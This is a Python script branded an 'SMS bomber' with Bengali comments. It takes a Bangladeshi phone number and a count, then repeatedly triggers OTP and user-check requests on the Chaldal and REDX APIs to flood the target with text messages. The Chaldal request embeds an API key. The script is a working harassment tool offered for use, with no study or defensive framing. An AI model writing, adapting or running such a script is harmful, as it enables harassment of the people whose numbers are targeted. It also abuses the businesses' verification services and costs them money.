import requests
import time
import os

def clear():
    os.system('clear')

def main():
    clear()
    print("========================================")
    print("      BD ULTIMATE SMS BOMBER v4.2       ")
    print("========================================")
    
    target = input("Enter Target Number (01XXXXXXXXX): ")
    try:
        limit = int(input("How many SMS to send?: "))
    except ValueError:
        limit = 2

    # নাম্বার ফরম্যাট ঠিক করা
    redx_target = "88" + target if not target.startswith("88") else target
    # চালডালের জন্য নাম্বার ফরম্যাট (উদা: +88019...)
    chaldal_target = "+88" + target if not target.startswith("+88") else target

    # আপডেট করা এপিআই লিস্ট
    api_list = [
        {
            "name": "Chaldal New",
            "method": "POST",
            "url": "https://chaldal.com/yolk/api-v4/Auth/RequestOtpVerificationWithApiKey?apiKey=0cAFcWeA7DXgfDnqfebh6bRwtZbO6ow2BEUGlFowlgw13RashprLXUz0y7BDEdkpebwpy3lr8TGkMZ_UnyERC74Pi0yu7",
            # চালডাল এখন স্ট্রিং আকারে এবং নির্দিষ্ট কি (Key) তে ডাটা নেয়
            "data": {"phoneNumber": chaldal_target, "otpType": 1, "deviceName": "Android", "deviceToken": ""}
        },
        {
            "name": "REDX",
            "method": "GET",
            "url": f"https://api.redx.com.bd/v4/redx/does-user-exist?phoneNumber={redx_target}"
        }
    ]

    headers = {
        "User-Agent": "Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/119.0.0.0 Mobile Safari/537.36",
        "Content-Type": "application/json",
        "Referer": "https://chaldal.com/",
        "Origin": "https://chaldal.com"
    }

    print(f"\nBombing started on: {target}\n")

    sent = 0
    while sent < limit:
        for api in api_list:
            if sent >= limit: break
            try:
                if api["method"] == "POST":
                    response = requests.post(api["url"], json=api["data"], headers=headers, timeout=15)
                else:
                    response = requests.get(api["url"], headers=headers, timeout=15)

                if response.status_code == 200:
                    sent += 1
                    print(f"[{sent}] SMS Sent via {api['name']} - Success!")
                else:
                    print(f"Failed via {api['name']} - Status: {response.status_code}")
            
            except Exception:
                print(f"Connection Error at {api['name']}. Retrying...")

            time.sleep(4) # ৪ সেকেন্ড বিরতি

    print("\n--- Mission Completed ---")

if __name__ == "__main__":
    main()
